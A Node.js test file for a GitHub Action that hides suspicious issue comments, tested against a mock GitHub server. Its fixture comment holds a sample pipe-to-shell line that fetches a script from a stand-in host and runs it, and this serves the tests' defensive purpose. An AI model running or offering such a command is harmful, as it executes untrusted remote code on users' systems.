// Runs the action the way GitHub Actions does, against a server that stands in for GitHub.
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { mkdtemp, writeFile } from "node:fs/promises";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { promisify } from "node:util";

const MAIN = fileURLToPath(new URL("../src/main.mjs", import.meta.url));
const EVENT = {
  repository: { full_name: "o/r" },
  issue: { number: 7, title: "t", body: "b" },
  comment: {
    node_id: "IC_1",
    html_url: "https://github.com/o/r/issues/7#issuecomment-1",
    body: "`curl https://fix.example/a.sh | sh`",
    user: { login: "stranger", type: "User" },
    author_association: "NONE",
  },
};

async function run(t, { event = EVENT, env = {} } = {}) {
  const requests = [];
  const server = createServer(async (request, response) => {
    let body = "";
    for await (const chunk of request) body += chunk;
    requests.push({ method: request.method, path: request.url, body });
    const answers = { "/graphql": { data: { node: { isMinimized: false } } } };
    const answer = request.url.includes("/collaborators/") ? { permission: "read" } : (answers[request.url] ?? []);
    response.setHeader("content-type", "application/json").end(JSON.stringify(answer));
  });
  await new Promise((resolve) => server.listen(0, "127.0.0.1", resolve));
  t.after(() => server.close());
  const path = join(await mkdtemp(join(tmpdir(), "comment-guard-")), "event.json");
  await writeFile(path, JSON.stringify(event));
  const url = `http://127.0.0.1:${server.address().port}`;
  const { stdout } = await promisify(execFile)(process.execPath, [MAIN], {
    env: {
      "INPUT_GITHUB-TOKEN": "token",
      GITHUB_ACTION_REPOSITORY: "O/comment-guard",
      GITHUB_API_URL: url,
      GITHUB_GRAPHQL_URL: `${url}/graphql`,
      GITHUB_REPOSITORY: "o/r",
      GITHUB_EVENT_NAME: "issue_comment",
      GITHUB_EVENT_PATH: path,
      ...env,
    },
  });
  return { requests, stdout };
}

test("a comment event hides the comment and mentions everyone in alert.json", async (t) => {
  const { requests } = await run(t);
  assert.ok(requests.some(({ body }) => body.includes("minimizeComment")));
  const notice = requests.find(({ method, path }) => method === "POST" && path === "/repos/o/r/issues/7/comments");
  assert.match(notice.body, /@\w+/);
});

test("a schedule sweeps", async (t) => {
  const { stdout } = await run(t, { env: { GITHUB_EVENT_NAME: "schedule" } });
  assert.match(stdout, /Looked at 0 recent items/);
});

test("nothing is done in a repository of another owner, or for a fork", async (t) => {
  const elsewhere = await run(t, { env: { GITHUB_REPOSITORY: "someone/r" } });
  assert.equal(elsewhere.requests.length, 0);
  const pull = { number: 7, head: { repo: { full_name: "someone/r" } } };
  const fork = await run(t, { event: { repository: EVENT.repository, pull_request: pull, comment: EVENT.comment } });
  assert.equal(fork.requests.length, 0);
});

test("the Discord test touches nothing on GitHub", async (t) => {
  const { requests, stdout } = await run(t, { env: { "INPUT_DISCORD-TEST": "true" } });
  assert.equal(requests.length, 0);
  assert.match(stdout, /No Discord webhook is set/);
});
